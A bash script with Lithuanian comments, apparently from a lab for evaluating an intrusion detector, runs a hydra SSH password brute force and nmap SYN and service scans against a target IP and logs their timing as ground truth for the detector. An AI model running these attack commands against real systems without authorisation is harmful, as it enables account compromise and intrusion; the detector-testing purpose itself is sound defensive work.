#!/usr/bin/env bash
# Linux atakos iš Kali prieš taikinį; kiekvienos pradžios/pabaigos laikas (UTC) rašomas
# į ground_truth.jsonl, o vėliau palyginamas su detektoriaus įspėjimais (lab/collect_ground_truth.py).
#
#   sudo TARGET=192.168.122.50 ./attacks.sh            # visi scenarijai
#   sudo TARGET=192.168.122.50 ./attacks.sh ssh_bruteforce
#
# Reikia: hydra, nmap (SYN skenavimui – root teisių). Taikinys — lab/linux/provision.sh paruoštas serveris (sshd + rsyslog TLS).
set -uo pipefail
TARGET="${TARGET:?Nurodykite TARGET=<taikinio IP>}"
# Nepaleista ataka būtų įrašyta kaip įvykusi, o vertinant laikoma nepastebėta.
command -v hydra >/dev/null && command -v nmap >/dev/null || { echo "Įdiekite hydra ir nmap" >&2; exit 1; }
[ "$(id -u)" -eq 0 ] || { echo "Paleiskite su sudo: SYN skenavimui reikia root teisių" >&2; exit 1; }
OUT="${OUT:-ground_truth.jsonl}"
USERLIST="${USERLIST:-/usr/share/wordlists/metasploit/unix_users.txt}"
PASSLIST="${PASSLIST:-/usr/share/wordlists/rockyou.txt}"

mark() {  # mark <technika> <pavadinimas> <start_iso> <end_iso>
  printf '{"technique":"%s","name":"%s","start":"%s","end":"%s","host":"%s"}\n' \
    "$1" "$2" "$3" "$4" "$TARGET" >> "$OUT"
}
run() {  # run <technika> <pavadinimas> <komanda...>
  local tech="$1" name="$2"; shift 2
  local start; start=$(date -u +%Y-%m-%dT%H:%M:%SZ)
  echo "== $name ($tech) =="
  "$@" || true
  mark "$tech" "$name" "$start" "$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  sleep $((RANDOM % 60 + 20))
}

ssh_bruteforce() {
  run T1110.001 ssh_bruteforce hydra -L "$USERLIST" -P <(head -50 "$PASSLIST") \
    -t 4 -f "ssh://$TARGET" -o hydra.log
}
port_scan() {
  run T1046 port_scan nmap -sS -T4 -p- "$TARGET" -oN nmap.log
}
service_scan() {
  run T1046 service_scan nmap -sV -T4 --top-ports 200 "$TARGET" -oN nmap-sv.log
}

[ $# -gt 0 ] || set -- ssh_bruteforce port_scan service_scan
for s in "$@"; do "$s"; done
echo "Ground truth: $OUT"
